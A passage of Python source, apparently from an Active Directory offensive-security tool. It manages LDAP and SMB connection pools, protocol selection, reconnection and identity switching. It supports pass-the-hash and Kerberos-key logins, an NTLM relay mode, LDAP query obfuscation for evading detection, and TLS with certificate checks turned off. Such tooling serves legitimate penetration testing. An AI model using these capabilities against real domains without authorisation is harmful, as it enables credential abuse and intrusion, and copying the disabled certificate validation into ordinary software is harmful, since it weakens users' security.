			logging.debug(f"[SMBConnectionPool] {self._pool_type} removed SMB connection for host: {entry.host}")
		if not removed:
			logging.debug(f"[SMBConnectionPool] {self._pool_type} no SMB connection found for host: {host}")

	def invalidate_connection(self, connection):
		"""Evict a specific dead SMBConnection instance from the pool."""
		removed = []
		with self._pool_lock:
			for key in [k for k, entry in list(self._pool.items()) if entry.connection is connection]:
				removed.append(self._pool.pop(key))
		for entry in removed:
			entry.close()
	
	def get_pool_stats(self):
		"""Get detailed statistics about the SMB connection pool"""
		with self._pool_lock:
			snapshot = list(self._pool.items())
			with self._attempts_lock:
				failed_attempts = len(self._connection_attempts)
			stats = {
				'protocol': 'SMB',
				'total_connections': len(snapshot),
				'max_connections': self.max_connections,
				'failed_attempts': failed_attempts,
				'hosts': {}
			}

		host_counts = {}
		for _, entry in snapshot:
			host_counts[entry.host] = host_counts.get(entry.host, 0) + 1

		for key, entry in snapshot:
			label = entry.host
			if host_counts.get(entry.host, 0) > 1 and isinstance(entry.auth_key, tuple) and len(entry.auth_key) >= 2:
				cred_label = f"{entry.auth_key[0]}\\{entry.auth_key[1]}" if entry.auth_key[0] else entry.auth_key[1]
				label = f"{entry.host} ({cred_label})"
			stats['hosts'][label] = {
				'last_used': entry.last_used,
				'use_count': entry.use_count,
				'age': time.time() - entry.created_time,
				'is_alive': entry.is_healthy,
				'last_check_time': entry.last_check_time
			}

		return stats

def apply_obfuscation(session, settings: ObfuscationSettings | None) -> None:
	if isinstance(session, LDAP3Connection):
		if settings is None:
			if 'detach_obfuscation' in globals() or 'powerview.lib.ldapx' in sys.modules:
				_lazy('detach_obfuscation')(session)
		else:
			_lazy('attach_obfuscation')(session, settings.obfuscator, settings.operations)
	elif _is_adws_connection(session):
		searches = settings is not None and "search" in settings.operations
		session.obfuscator = settings.obfuscator if searches else None


class CONNECTION:
	obfuscation = None

	@property
	def ldap_session(self):
		lock = session_lock(self)
		with lock:
			if lock.interrupted and not lock.recovering:
				if not lock.owner.reset_connection(fresh=True):
					raise ConnectionError('LDAP session interrupted; relay again' if getattr(lock.owner, '_relayed_session', False) else 'LDAP session recovery failed')
			return getattr(lock.owner or self, '_ldap_session', None)

	@ldap_session.setter
	def ldap_session(self, value):
		lock = session_lock(self)
		target = lock.owner or self
		if value is not None:
			previous = getattr(target, '_ldap_session', None)
			if previous is not None and '_powerview_query_cache' in vars(previous):
				value._powerview_query_cache = previous._powerview_query_cache
			share_session_lock(target, value)
			target = session_lock(self).owner or target
			apply_obfuscation(value, target.obfuscation)
		target._ldap_session = value
		if target is not self:
			self._ldap_session = value

	def _new_ldap3_connection(self, *args, auto_bind: str = ldap3.AUTO_BIND_NONE, **kwargs) -> ldap3.Connection:
		connection = ldap3.Connection(*args, **kwargs)
		apply_obfuscation(connection, self.obfuscation)
		# Bind only once the interceptor is attached, so the bind-time RootDSE and schema reads are obfuscated too.
		if auto_bind != ldap3.AUTO_BIND_NONE:
			connection.auto_bind = auto_bind
			connection._do_auto_bind()
		return connection

	def set_obfuscation(self, settings: ObfuscationSettings | None) -> None:
		pending, seen = [self], set()
		while pending:
			connection = pending.pop()
			if id(connection) in seen:
				continue
			seen.add(id(connection))
			connection.obfuscation = settings
			session = getattr(connection, '_ldap_session', None)
			if session is not None:
				apply_obfuscation(session, settings)
			pool = getattr(connection, '_connection_pool', None)
			if pool is not None:
				pending.extend(entry.connection for entry in pool.entries())

	@staticmethod
	def _get_formatter():
		return _LDAP_FORMATTERS

	def _resolve_protocol(self, tls):
		"""Resolve protocol name, SSL flag, and port based on current protocol settings and TLS context.

		Returns:
			tuple: (proto_name, use_ssl, port)
		"""
		if tls:
			if self.use_ldaps:
				return "LDAPS", True, self.port or 636
			elif self.use_gc_ldaps:
				return "GCssl", True, self.port or 3269
		else:
			if self.use_gc:
				return "GC", False, self.port or 3268
			elif self.use_ldap:
				return "LDAP", False, self.port or 389
		return None, None, None

	@staticmethod
	def _ldaps_tls(legacy=False):
		if legacy:
			return ldap3.Tls(validate=ssl.CERT_NONE, version=ssl.PROTOCOL_TLSv1, ciphers='ALL:@SECLEVEL=0')
		return ldap3.Tls(validate=ssl.CERT_NONE, version=ssl.PROTOCOL_TLS_CLIENT)

	def _wants_channel_binding(self, use_ssl, channel_binding=None):
		if channel_binding is None:
			channel_binding = getattr(self, 'channel_binding', True)
		return bool(use_ssl and channel_binding and getattr(self, 'channel_binding_supported', False))

	def _wants_sign_and_seal(self, use_ssl, sign_and_seal=None):
		if sign_and_seal is None:
			sign_and_seal = getattr(self, 'sign_and_seal', True)
		return bool(not use_ssl and sign_and_seal and getattr(self, 'sign_and_seal_supported', False))

	def _security_kwargs(self, use_ssl, auth_method, sasl_mechanism=None, sign_and_seal=None, channel_binding=None):
		ntlm = auth_method == ldap3.NTLM
		gssapi = auth_method == ldap3.SASL and sasl_mechanism == ldap3.KERBEROS
		# ldap3 only accepts channel_binding for NTLM; GSSAPI binds the TLS channel itself
		if ntlm and self._wants_channel_binding(use_ssl, channel_binding):
			return {"channel_binding": ldap3.TLS_CHANNEL_BINDING}
		if (ntlm or gssapi) and self._wants_sign_and_seal(use_ssl, sign_and_seal):
			return {"session_security": ldap3.ENCRYPT}
		return {}

	def _set_session_security_state(self, session=None, channel_binding=False):
		self.sign_and_seal_active = (isinstance(getattr(session, 'socket', None), SaslSocket)
			or getattr(session, 'session_security', None) == getattr(ldap3, 'ENCRYPT', object()))
		self.channel_binding_active = bool(channel_binding)

	def _signing_required_error(self, auth_method):
		if auth_method == ldap3.SIMPLE:
			return "LDAP signing is enforced and SIMPLE binds over plain LDAP cannot be signed. Use LDAPS or NTLM/Kerberos"
		if not getattr(self, 'sign_and_seal', True):
			return "LDAP signing is enforced by the server. Remove --no-sign-and-seal or use LDAPS"
		if not getattr(self, 'sign_and_seal_supported', False):
			return "LDAP signing is enforced but the installed ldap3 does not support sign and seal. Use LDAPS"
		return "LDAP signing is enforced by the server"

	def _channel_binding_required_error(self):
		if not getattr(self, 'channel_binding', True):
			return "LDAP channel binding is enforced by the server. Remove --no-channel-binding"
		if not getattr(self, 'channel_binding_supported', False):
			return "LDAP channel binding is enforced but the installed ldap3 does not support channel binding"
		return "LDAP channel binding is enforced and the server rejected the channel binding token"

	def __init__(self, args, _is_child=False, _pfx_creds=None):
		session_lock(self)
		self.args = args
		self._is_child = _is_child
		if _is_child:
			self._connection_pool = None
			self._smb_pool = None
		else:
			self._connection_pool = ConnectionPool(
				max_connections=getattr(args, 'max_connections', 10),
				cleanup_interval=getattr(args, 'pool_cleanup_interval', 0),
				keepalive_interval=0 if getattr(args, 'query', None) else getattr(args, 'keepalive_interval', 0)
			)
			self._smb_pool = SMBConnectionPool(
				max_connections=20,
				cleanup_interval=0 if getattr(args, 'query', None) else getattr(args, 'pool_cleanup_interval', 0),
				keepalive_interval=0 if getattr(args, 'query', None) else getattr(args, 'keepalive_interval', 0)
			)

		self.username = args.username
		self.password = args.password
		self.domain = args.domain
		self.auth_domain = args.domain  # self.domain follows the DC's naming context after bind
		self.lmhash = args.lmhash
		self.nthash = args.nthash
		self.use_kerberos = args.use_kerberos
		self.use_simple_auth = args.use_simple_auth
		self.use_ldap = args.use_ldap
		self.use_ldaps = args.use_ldaps
		self.use_gc = args.use_gc
		self.use_gc_ldaps = args.use_gc_ldaps
		self.use_adws = args.use_adws
		self.proto = None
		self.port = args.port
		self.hashes = args.hashes
		self.auth_aes_key = args.auth_aes_key
		if self.auth_aes_key is not None and self.use_kerberos is False:
			self.use_kerberos = True
		self.no_pass = args.no_pass
		if args.nameserver is None and is_ipaddress(args.ldap_address) and not is_proxychains():
			logging.debug(f"Using {args.ldap_address} as nameserver")
			self.nameserver = args.ldap_address
		elif args.nameserver and is_ipaddress(args.nameserver):
			self.nameserver = args.nameserver
		else:
			self.nameserver = None
		self.use_system_ns = args.use_system_ns
		self.stack_trace = args.stack_trace
		self.ldap_user_dn = args.ldap_user_dn

		self.pfx = args.pfx
		self.pfx_pass = None
		self.do_certificate = True if (self.pfx is not None or _pfx_creds is not None) else False

		if _pfx_creds is not None:
			self.key, self.cert = _pfx_creds
		elif self.pfx:
			try:
				with open(self.pfx, "rb") as f:
					pfx = f.read()
			except FileNotFoundError as e:
				logging.error(str(e))
				raise ConnectionSetupError(str(e))

			try:
				logging.debug("Loading certificate without password")
				self.key, self.cert = _lazy('load_pfx')(pfx)
			except ValueError as e:
				if "Invalid password or PKCS12 data" in str(e):
					logging.warning("Certificate requires password. Supply password")
					from getpass import getpass
					self.pfx_pass = getpass("Password:").encode()
					try:
						self.key, self.cert = _lazy('load_pfx')(pfx, self.pfx_pass)
					except Exception as pass_err:
						logging.error(f"Failed to load certificate: {str(pass_err)}")
						raise ConnectionSetupError(f"Failed to load certificate: {str(pass_err)}") from pass_err
				else:
					logging.error(f"Failed to load certificate: {str(e)}")
					raise ConnectionSetupError(f"Failed to load certificate: {str(e)}") from e
			except Exception as e:
				logging.error(f"Unknown error: {str(e)}")
				raise ConnectionSetupError(f"Failed to load certificate: {str(e)}") from e
		
		# auth method
		self.auth_method = ldap3.NTLM
		if self.use_simple_auth:
			self.auth_method = ldap3.SIMPLE
		elif self.do_certificate or self.use_kerberos:
			self.auth_method = ldap3.SASL

		# relay option
		self.relay = args.relay
		self.relay_host = args.relay_host
		self.relay_port = args.relay_port

		if is_valid_fqdn(args.ldap_address) and not self.use_kerberos:
			_ldap_address = host2ip(args.ldap_address, nameserver=self.nameserver, dns_timeout=5, use_system_ns = self.use_system_ns)
			if not _ldap_address:
				logging.error(f"Couldn't resolve {args.ldap_address}")
				raise ConnectionSetupError(f"Couldn't resolve {args.ldap_address}")
			self.ldap_address = _ldap_address
		else:
			self.ldap_address = args.ldap_address

		self.dc_ip = args.dc_ip if args.dc_ip else self.ldap_address
		self.kdcHost = self.dc_ip
		self.targetDomain = None

		# Record whether the caller explicitly requested a TLS-only LDAP protocol
		# before defaulting unset protocol flags to LDAPS.
		self._explicit_tls_proto = bool(self.use_ldaps or self.use_gc_ldaps)

		# if no protocol is specified, use ldaps
		if not self.use_ldap and not self.use_ldaps and not self.use_gc and not self.use_gc_ldaps and not self.use_adws:
			self.use_ldaps = True

		self.obfuscation = ObfuscationSettings.from_args(args)
		self.ldap_session = None
		self.ldap_server = None

		self.wmi_conn = None
		self.dcom = None
		self._wmi_sessions = []
		self._wmi_lock = threading.Lock()
		self.TGT = None
		self.TGS = None

		_hide_local_hostname()

		self.sign_and_seal_supported = hasattr(ldap3, 'SIGN') and hasattr(ldap3, 'ENCRYPT')
		self.channel_binding_supported = hasattr(ldap3, 'TLS_CHANNEL_BINDING')
		self.sign_and_seal = getattr(args, 'sign_and_seal', True)
		self.channel_binding = getattr(args, 'channel_binding', True)
		if self.sign_and_seal and not self.sign_and_seal_supported:
			logging.warning('Installed ldap3 does not support LDAP sign and seal')
		if self.channel_binding and not self.channel_binding_supported:
			logging.warning('Installed ldap3 does not support TLS channel binding')
		self.sign_and_seal_active = False
		self.channel_binding_active = False
		self._native_gssapi_supported = None
		self._cached_server_info = None
		self._cached_schema_info = None
		self._cached_domain_info = None

	def _is_fresh_session_ready(self):
		session = getattr(self, '_ldap_session', None)
		if session is None or getattr(session, 'closed', False) is True:
			return False
		bound = getattr(session, 'bound', None)
		if bound is False:
			return False
		if bound is None:
			return bool(self.is_connection_alive())
		if hasattr(session, 'is_connection_alive'):
			return bool(session.is_connection_alive())
		return True

	@session_locked
	def switch_identity(self, domain, username, password='', lmhash='', nthash=''):
		old_session = self.ldap_session
		if _is_adws_connection(old_session) or getattr(self, 'use_adws', False):
			target = getattr(getattr(old_session, 'server', None), 'host', None) or getattr(self, 'ldap_address', None) or getattr(self, 'dc_ip', None)
			self.ldap_server, self.ldap_session = self.init_adws_connection(
				target,
				domain=domain,
				username=username,
				password=password,
				lmhash=lmhash,
				nthash=nthash,
				use_kerberos=False,
			)
		elif isinstance(old_session, ldap3.Connection):
			tls = self._ldaps_tls() if old_session.server.ssl else None
			try:
				self.ldap_server, self.ldap_session = self.init_ldap_connection(
					old_session.server.host,
					tls,
					domain,
					username,
					password,
					lmhash,
					nthash,
					auth_method=ldap3.NTLM,
				)
			except ldap3.core.exceptions.LDAPSocketOpenError as e:
				if old_session.server.ssl and not self._is_tcp_connect_failure(e):
					logging.warning(f"[Login-As] TLS handshake failed ({e}); retrying with legacy TLSv1")
					self.ldap_server, self.ldap_session = self.init_ldap_connection(
						old_session.server.host,
						self._ldaps_tls(legacy=True),
						domain,
						username,
						password,
						lmhash,
						nthash,
						auth_method=ldap3.NTLM,
					)
				else:
					raise
		else:
			raise ConnectionSetupError("Login-As is only supported on LDAP and ADWS sessions")

		try:
			old_session.unbind()
		except Exception:
			pass
		self.domain, self.username, self.password = domain, username, password
		self.auth_domain = domain
		self.lmhash, self.nthash, self.hashes = lmhash, nthash, f'{lmhash}:{nthash}' if nthash else None
		self.use_kerberos, self.do_certificate, self.auth_method = False, False, ldap3.NTLM
		self.auth_aes_key, self.TGT, self.TGS = None, None, None
		self._cached_whoami = None
		for pool_attr in ('_connection_pool', '_smb_pool'):
			pool = getattr(self, pool_attr, None)
			if pool is not None:
				with pool._pool_lock:
					entries = list(pool._pool.values())
					pool._pool.clear()
				for entry in entries:
					entry.close()
		if getattr(self, '_primary_domain_registered', False) and getattr(self, '_connection_pool', None) is not None:
			try:
				primary_domain = self.get_domain() or domain
			except Exception:
				primary_domain = domain
			if primary_domain:
				self.add_domain_connection(primary_domain, verify_alive=False)

	def add_domain_connection(self, domain, *, verify_alive=True):
		if getattr(self, '_connection_pool', None) is None:
			return
		self._connection_pool.add_connection(self, domain, owns_connection=False, verify_alive=verify_alive)
		self._primary_domain_registered = True

	def get_domain_connection(self, domain, *, timeout=None, max_retries=2):
		if not domain:
			return self
			
		domain = domain.lower()
		
		if domain == self.get_domain().lower():
			if self.is_connection_alive():
				try:
					self.add_domain_connection(domain, verify_alive=False)
					logging.debug(f"Added primary domain {domain} to pool")
				except Exception as e:
					logging.debug(f"Failed to add primary domain to pool: {str(e)}")
				return self
			else:
				logging.debug("Primary domain connection is dead, resetting primary connection")
				if self.reset_connection(fresh=True):
					return self
				raise ConnectionError(f"Failed to reconnect primary domain {domain}")

		attempts = max(1, int(max_retries))
		dns_timeout = min(3, timeout) if timeout is not None else 3

		def connection_factory():
			pfx_creds = (self.key, self.cert) if getattr(self, 'do_certificate', False) and hasattr(self, 'key') and hasattr(self, 'cert') else None
			child_args = self.args
			if timeout is not None and child_args is not None:
				import copy
				child_args = copy.copy(child_args)
				cur_timeout = getattr(child_args, 'ldap_timeout', 30)
				child_args.ldap_timeout = min(cur_timeout, timeout) if cur_timeout else timeout
			new_conn = CONNECTION(child_args, _is_child=True, _pfx_creds=pfx_creds)
			try:
				new_conn.auth_domain = self._bind_domain()
				new_conn.username = self.username
				new_conn.password = self.password
				new_conn.lmhash = self.lmhash
				new_conn.nthash = self.nthash
				new_conn.auth_aes_key = self.auth_aes_key
				if getattr(self, 'TGT', None) is not None:
					new_conn.TGT = self.TGT
				new_conn.TGS = None
				new_conn.use_kerberos = self.use_kerberos
				new_conn.use_simple_auth = self.use_simple_auth
				new_conn.do_certificate = getattr(self, 'do_certificate', False)
				new_conn.auth_method = self.auth_method
				new_conn.use_ldap = self.use_ldap
				new_conn.use_ldaps = self.use_ldaps
				new_conn.use_gc = self.use_gc
				new_conn.use_gc_ldaps = self.use_gc_ldaps
				new_conn.use_adws = self.use_adws
				new_conn._explicit_tls_proto = getattr(self, '_explicit_tls_proto', False)
				new_conn.sign_and_seal = getattr(self, 'sign_and_seal', True)
				new_conn.channel_binding = getattr(self, 'channel_binding', True)
				new_conn.nameserver = getattr(self, 'nameserver', None)
				new_conn.use_system_ns = getattr(self, 'use_system_ns', False)
				new_conn.port = getattr(self, 'port', None)
				new_conn.obfuscation = self.obfuscation
				new_conn._native_gssapi_supported = getattr(self, '_native_gssapi_supported', None)

				updated_addr = new_conn.update_temp_ldap_address(domain)
				if not updated_addr:
					raise ConnectionSetupError(f"Failed to resolve LDAP address for domain {domain}")
				if new_conn.use_kerberos:
					kdc_ip = None
					if new_conn.nameserver and is_valid_fqdn(updated_addr):
						kdc_ip = host2ip(
							updated_addr,
							nameserver=new_conn.nameserver,
							dns_timeout=dns_timeout,
							use_system_ns=new_conn.use_system_ns,
							no_prompt=True
						)
						if not (kdc_ip and is_ipaddress(kdc_ip)):
							kdc_ip = None
					new_conn.dc_ip = kdc_ip
					new_conn.kdcHost = kdc_ip
				elif is_ipaddress(updated_addr):
					new_conn.dc_ip = updated_addr

				ready = False
				for attempt in range(attempts):
					try:
						new_conn.ldap_server, new_conn.ldap_session = new_conn.init_ldap_session()
						if new_conn._is_fresh_session_ready():
							ready = True
							break
					except Exception as e:
						if attempt == attempts - 1:
							raise
						logging.debug(f"Connection attempt {attempt+1} to {domain} failed: {str(e)}")
						time.sleep(0.5)

				if not ready:
					raise ConnectionError(f"Failed to establish working connection to domain {domain}")

				return new_conn
			except Exception:
				try:
					new_conn.close()
				except Exception:
					pass
				raise
		
		# Use the connection pool instead of manual management
		if getattr(self, '_connection_pool', None) is None:
			self._connection_pool = ConnectionPool(
				max_connections=getattr(self.args, 'max_connections', 10),
				cleanup_interval=0,
				keepalive_interval=0,
			)
		try:
			connection = self._connection_pool.get_connection(domain, connection_factory, verify_alive=False)
			logging.debug(f"Retrieved connection for domain {domain} from pool")
			return connection
		except Exception as e:
			logging.warning(f"Failed to get connection for domain {domain}: {str(e)}")
			raise

	def get_alt_server_info(self, address=None, read_server_info=False):
		host = address or getattr(self, 'ldap_address', None) or self.args.ldap_address
		timeout = getattr(self.args, "ldap_timeout", 30)
		get_info = ldap3.DSA if read_server_info else ldap3.NONE
		candidates = [(False, 389, None), (True, 636, self._ldaps_tls())]
		if getattr(self, 'use_ldaps', False) or getattr(self, 'use_gc_ldaps', False):
			candidates.reverse()
		last_error = None
		for use_ssl, default_port, tls in candidates:
			port = self.port if (getattr(self, 'port', None) and ((use_ssl and (self.use_ldaps or self.use_gc_ldaps)) or (not use_ssl and (self.use_ldap or self.use_gc)))) else default_port
			_server = ldap3.Server(host, port=port, use_ssl=use_ssl, tls=tls, get_info=get_info, connect_timeout=timeout)
			_connection = self._new_ldap3_connection(_server, receive_timeout=timeout)
			try:
				_connection.open(read_server_info=read_server_info)
				_connection.search(
					search_base='',
					search_filter='(objectClass=*)',
					search_scope=ldap3.BASE,
					attributes=['dnsHostName', 'defaultNamingContext', 'namingContexts', 'supportedCapabilities'],
					dereference_aliases=ldap3.DEREF_NEVER
				)
				if not _connection.response:
					return {}
				return _connection.response[0].get('attributes', {})
			except Exception as exc:
				last_error = exc
			finally:
				try:
					_connection.unbind()
				except Exception:
					pass
		if last_error is not None:
			raise last_error
		return {}

	@staticmethod
	def _server_domain_from_info(server):
		try:
			other = getattr(getattr(server, 'info', None), 'other', None)
			contexts = other.get("defaultNamingContext") if isinstance(other, dict) else None
			if isinstance(contexts, list) and contexts:
				return dn2domain(contexts[0])
			if isinstance(contexts, str) and contexts:
				return dn2domain(contexts)
		except Exception:
			pass
		return None

	@staticmethod
	def _is_tcp_connect_failure(error):
		cause = getattr(error, '__cause__', None) or getattr(error, '__context__', None)
		if isinstance(error, (ConnectionRefusedError, TimeoutError, socket.timeout)) or isinstance(cause, (ConnectionRefusedError, TimeoutError, socket.timeout)):
			return True
		text = str(error).lower()
		return any(marker in text for marker in ('connection refused', 'timed out', 'no route to host', 'network is unreachable'))

	def get_pool_stats(self):
		stats = {
			'timestamp': time.time(),
			'pools': {}
		}
		
		try:
			if getattr(self, '_connection_pool', None) is not None:
				ldap_stats = self._connection_pool.get_pool_stats()
				ldap_stats['protocol'] = 'LDAP'
				stats['pools']['ldap'] = ldap_stats
			else:
				stats['pools']['ldap'] = {
					'protocol': 'LDAP',
					'status': 'not_initialized',
					'total_connections': 0,
					'max_connections': 0,
					'failed_attempts': 0,
					'domains': {}
				}
		except Exception as e:
			logging.debug(f"Error getting LDAP pool stats: {str(e)}")
			stats['pools']['ldap'] = {
				'protocol': 'LDAP',
				'error': str(e),
				'total_connections': 0,
				'max_connections': 0,
				'failed_attempts': 0,
				'domains': {}
			}
		
		try:
			if getattr(self, '_smb_pool', None) is not None:
				smb_stats = self._smb_pool.get_pool_stats()
				stats['pools']['smb'] = smb_stats
			else:
				stats['pools']['smb'] = {
					'protocol': 'SMB',
					'status': 'not_initialized',
					'total_connections': 0,
					'max_connections': 0,
					'failed_attempts': 0,
					'hosts': {}
				}
		except Exception as e:
			logging.debug(f"Error getting SMB pool stats: {str(e)}")
			stats['pools']['smb'] = {
				'protocol': 'SMB',
				'error': str(e),
				'total_connections': 0,
				'max_connections': 0,
				'failed_attempts': 0,
				'hosts': {}
			}
		
		# Calculate combined totals
		stats['summary'] = {
			'total_connections': (
				stats['pools']['ldap'].get('total_connections', 0) + 
				stats['pools']['smb'].get('total_connections', 0)
			),
			'total_max_connections': (
				stats['pools']['ldap'].get('max_connections', 0) + 
				stats['pools']['smb'].get('max_connections', 0)
			),
			'total_failed_attempts': (
				stats['pools']['ldap'].get('failed_attempts', 0) + 
				stats['pools']['smb'].get('failed_attempts', 0)
			),
			'ldap_domains': len(stats['pools']['ldap'].get('domains', {})),
			'smb_hosts': len(stats['pools']['smb'].get('hosts', {})),
			'pool_utilization': {
				'ldap': (
					stats['pools']['ldap'].get('total_connections', 0) / 
					max(stats['pools']['ldap'].get('max_connections', 1), 1) * 100
				),
				'smb': (
					stats['pools']['smb'].get('total_connections', 0) / 
					max(stats['pools']['smb'].get('max_connections', 1), 1) * 100
				)
			}
		}
		
		return stats

	def _ensure_schema_info(self, server, session):
		if server is None or session is None:
			return
		if not isinstance(server, LDAP3Server) and not _is_adws_server(server):
			return
		if not hasattr(server, 'attach_schema_info') or not hasattr(server, '_get_schema_info'):
			return
		if getattr(server, '_schema_info', None) is not None:
			return
		strategy = getattr(session, 'strategy', None)
		if getattr(strategy, 'no_real_dsa', False):
			return
		info = getattr(server, 'info', None)
		if info is None:
			return

		cache_key = _schema_cache_key(info)
		use_disk_cache = not getattr(getattr(self, 'args', None), 'no_cache', False)
		cached = _get_cached_schema(cache_key, use_disk=use_disk_cache) if cache_key else None
		if cached is not None:
			server.attach_schema_info(cached)
			_format_dsa_info_with_schema(server, cached)
			logging.debug(f"[SchemaCache] Attached cached schema for {cache_key}")
			return

		try:
			server._get_schema_info(session)
		except Exception as e:
			logging.debug(f"[SchemaCache] Schema fetch failed: {e}")
			return

		schema = getattr(server, 'schema', None)
		if schema is not None and cache_key:
			try:
				valid = schema.is_valid() if hasattr(schema, 'is_valid') else True
			except Exception:
				valid = True
			if valid:
				_store_cached_schema(cache_key, schema, use_disk=use_disk_cache)

	def get_server_info(self, raw=False):
		server = getattr(self, 'ldap_server', None)
		info = getattr(server, 'info', None)
		if info is None:
			return None
		if raw:
			return info
		cached = getattr(self, '_cached_server_info', None)
		if cached is not None and cached[0] is server and cached[1] is info:
			return cached[2]
		parsed = json.loads(info.to_json())
		self._cached_server_info = (server, info, parsed)
		return parsed

	def get_schema_info(self, raw=False):
		server = getattr(self, 'ldap_server', None)
		schema = getattr(server, 'schema', None)
		if schema is None:
			return None
		if raw:
			return schema
		cached = getattr(self, '_cached_schema_info', None)
		if cached is not None and cached[0] is server and cached[1] is schema:
			return cached[2]
		parsed = json.loads(schema.to_json())
		self._cached_schema_info = (server, schema, parsed)
		return parsed

	def set_domain(self, domain):
		self.domain = domain.lower()

	def _bind_domain(self):
		auth_domain = getattr(self, 'auth_domain', None) or self.domain
		# Only the original connection can expand a short Kerberos realm for its children.
		if (self.use_kerberos and auth_domain and '.' not in auth_domain
				and not getattr(self, 'targetDomain', None) and self.domain and is_valid_fqdn(self.domain)):
			flatname = self.domain.partition('.')[0]
			if auth_domain.casefold() == flatname.casefold():
				return self.domain
		return auth_domain

	def get_domain(self):
		server = getattr(self, 'ldap_server', None)
		info = getattr(server, 'info', None)
		if info is None:
			return self.domain.lower() if self.domain else None

		cached = getattr(self, '_cached_domain_info', None)
		if cached is not None and cached[0] is server and cached[1] is info:
			return cached[2]

		attrs = getattr(info, 'other', None) or getattr(info, 'raw', None)
		if not isinstance(attrs, dict):
			serialized = self.get_server_info()
			attrs = serialized.get('raw', {}) if isinstance(serialized, dict) else {}

		def _first_str(key):
			values = attrs.get(key)
			if not values:
				return None
			val = values[0] if isinstance(values, (list, tuple)) else values
			if isinstance(val, bytes):
				return val.decode('utf-8', errors='replace')
			return str(val)

		resolved = None
		ldap_service_name = _first_str('ldapServiceName')
		if ldap_service_name:
			service_parts = ldap_service_name.split('@')
			if len(service_parts) > 1:
				domain = service_parts[1].lower()
				if '.' in domain:
					resolved = domain

		if resolved is None:
			default_naming_context = _first_str('defaultNamingContext')
			if default_naming_context:
				domain_parts = []
				for part in default_naming_context.split(','):
					if part.strip().upper().startswith('DC='):
						domain_parts.append(part.strip()[3:])
				if domain_parts:
					resolved = '.'.join(domain_parts).lower()

		if resolved is None:
			dns_hostname = _first_str('dnsHostName')
			if dns_hostname:
				hostname_parts = dns_hostname.split('.')
				if len(hostname_parts) > 1:
					resolved = '.'.join(hostname_parts[1:]).lower()

		if resolved is not None:
			self._cached_domain_info = (server, info, resolved)
			return resolved

		return self.domain.lower() if self.domain else None

	def set_targetDomain(self, domain):
		"""
		Set or reset the target domain for cross-domain operations.
		
		Args:
			domain: The target domain name or None to reset to primary domain
		"""
		self.targetDomain = domain

	def get_username(self):
		return self.username

	def get_TGT(self):
		return self.TGT

	def set_ldap_address(self, ldap_address):
		self.ldap_address = ldap_address

	def get_ldap_address(self):
		return self.ldap_address

	def update_temp_ldap_address(self, server):
		if self.use_kerberos and not is_valid_fqdn(server):
			logging.error("Kerberos authentication requires a valid FQDN, not an IP address.")
			return None

		if is_valid_fqdn(server):
			ldap_address = get_principal_dc_address(
				server, 
				self.nameserver, 
				use_system_ns=self.use_system_ns,
				resolve_ip=False if self.use_kerberos else True
			)
		elif is_ipaddress(server):
			ldap_address = server 
		else:
			logging.error("Invalid server address. Must be either an FQDN or IP address.")
			return None

		# Set the target domain and ldap address
		self.ldap_address = ldap_address
		self.targetDomain = server.lower()
		
		# Log the appropriate message based on whether we're in proxy mode
		if self.nameserver is None and not self.use_system_ns and is_valid_fqdn(ldap_address):
			logging.debug(f"Using proxy-compatible mode for {server} -> {ldap_address}")
		else:
			logging.debug(f"Updated LDAP address to {ldap_address} for domain {self.targetDomain}")

		return ldap_address

	def get_proto(self):
		return self.proto

	def set_proto(self, proto):
		self.use_ldaps = False
		self.use_ldap = False
		self.use_gc_ldaps = False
		self.use_gc = False
		self.use_adws = False

		if proto.lower() == "ldaps":
			self.use_ldaps = True
		elif proto.lower() == "ldap":
			self.use_ldap = True
		elif proto.lower() == "gc":
			self.use_gc = True
		elif proto.lower() == "gc_ldaps":
			self.use_gc_ldaps = True
		elif proto.lower() == "adws":
			self.use_adws = True
		else:
			raise ValueError(f"Invalid protocol: {proto}")

	def get_nameserver(self):
		if self.use_system_ns:
			return get_system_nameserver()
		return self.nameserver

	@session_locked
	def who_am_i(self):
		if hasattr(self, '_cached_whoami') and self._cached_whoami is not None:
			return self._cached_whoami
		try:
			whoami = self.ldap_session.extend.standard.who_am_i()
			if whoami:
				whoami = whoami.split(":")[-1]
		except Exception as e:
			whoami = f"{self.get_domain()}\\{self.get_username()}"
		self._cached_whoami = whoami if whoami else "ANONYMOUS"
		return self._cached_whoami

	def _extract_username_from_whoami(self):
		"""Safely extract username from LDAP who_am_i response."""
		try:
			whoami = self.ldap_session.extend.standard.who_am_i()
			if whoami:
				self._cached_whoami = whoami.split(":")[-1]
				if "\\" in whoami:
					return whoami.split("\\", 1)[1]
				if ":" in whoami:
					return whoami.split(":")[-1]
				return whoami
			return self.username
		except Exception:
			return self.username

	@session_locked
	def reset_connection(self, max_retries=3, fresh=False):
		"""
		Reset and reconnect the LDAP connection using exponential backoff strategy.
		First tries rebind(), then falls back to a full fresh connection if the
		socket/TLS state is corrupted (common with LDAPS).

		Args:
			max_retries (int): Maximum number of reconnection attempts
			fresh (bool): Replace the session without attempting a rebind.

		Returns:
			bool: True if reconnection successful, False otherwise
		"""
		if getattr(self, "_closing", False):
			return False
		lock = session_lock(self)
		if lock.owner is not None and lock.owner is not self:
			return lock.owner.reset_connection(max_retries=max_retries, fresh=fresh)
		if getattr(self, '_relayed_session', False):
			lock.interrupted = True
			logging.error('LDAP session cannot be reauthenticated; relay again')
			return False
		fresh = fresh or lock.interrupted
		lock.interrupted = True
		lock.recovering = True
		try:
			return self._reset_connection(max_retries, fresh)
		finally:
			lock.recovering = False

	def _reset_connection(self, max_retries, fresh):
		self._cached_whoami = None
		retry_count = 0
		success = False

		while retry_count < max_retries and not success:
			try:
				if retry_count > 0:
					backoff_time = (2 ** retry_count) + random.uniform(0, 1)
					logging.info(f"LDAP reconnection attempt {retry_count+1}/{max_retries} after {backoff_time:.2f} seconds")
					time.sleep(backoff_time)

				if (retry_count == 0 and not fresh
						and getattr(self.ldap_session, 'authentication', None) != ldap3.NTLM
						and getattr(self.ldap_session, 'sasl_mechanism', None) != ldap3.KERBEROS):
					# NTLM and Kerberos sessions need a fresh transport; ldap3's rebind would redo the bind natively.
					rebound = self.ldap_session.rebind()
					session_ready = (rebound is not False) and self._is_fresh_session_ready()
				else:
					logging.debug("Creating fresh LDAP connection")
					try:
						if fresh:
							if isinstance(self.ldap_session, ldap3.Connection):
								self.ldap_session.strategy.close()
							else:
								self.ldap_session.close()
						else:
							self.ldap_session.unbind()
					except Exception:
						pass
					self.ldap_server, self.ldap_session = self.init_ldap_session()
					session_ready = self._is_fresh_session_ready()

				if session_ready:
					if getattr(self, '_primary_domain_registered', False):
